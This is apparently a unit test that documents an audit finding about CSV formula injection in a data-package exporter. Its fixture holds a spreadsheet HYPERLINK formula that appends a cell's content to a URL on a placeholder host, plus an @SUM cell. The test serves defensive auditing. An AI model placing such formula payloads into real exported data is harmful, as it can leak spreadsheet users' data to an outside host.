/**
 * @file test/unit/datapackage-csv-formula-cells.test.ts
 * @author Jouni Miikki
 * SPDX-License-Identifier: MIT
 * @description The canonical CSV of a data package (services/datapackage/table.ts toCsv) writes a cell
 *   that begins with = + - or @ unchanged (security audit 2026-12, F-4bb9ed7ba1, CWE-1236). This pins
 *   both halves of the owner's decision: a spreadsheet that opens the downloaded file reads such a cell
 *   as a formula (the risk), and a machine reader (pandas, DuckDB, the OData feed) gets the value
 *   exactly as published, which is why the bytes and their hash stay as they are (the use). Not a
 *   fix: the owner decides whether a separate spreadsheet-safe download is added.
 * @usage cd aimeat && pnpm exec vitest run test/unit/datapackage-csv-formula-cells.test.ts
 * @version-history
 *   v1.0.0 — 2026-12-14 — Initial (security audit 2026-12, F-4bb9ed7ba1).
 */
import { describe, it, expect } from 'vitest';
import { toCsv, fromCsv, inferSchema } from '../../src/services/datapackage/table.js';

const ROWS = [
    { name: '=HYPERLINK("https://example.invalid/?d="&A1,"open")', note: '+1 more' },
    { name: '@SUM(1+1)', note: '-2 left' },
];

describe('the canonical CSV and a cell that starts with a formula character (F-4bb9ed7ba1)', () => {
    const schema = inferSchema(ROWS);
    const csv = toCsv(ROWS, schema).toString('utf8');

    it('proof: each such cell starts with its formula character in the bytes a spreadsheet opens', () => {
        const lines = csv.trimEnd().split('\n');
        expect(lines[1]!.startsWith('"=HYPERLINK(')).toBe(true);
        expect(lines[1]!.endsWith(',+1 more')).toBe(true);
        expect(lines[2]).toBe('@SUM(1+1),-2 left');
    });

    it('use kept: a machine reader gets every value back exactly as published', () => {
        expect(fromCsv(Buffer.from(csv, 'utf8'), schema)).toEqual(ROWS);
    });
});
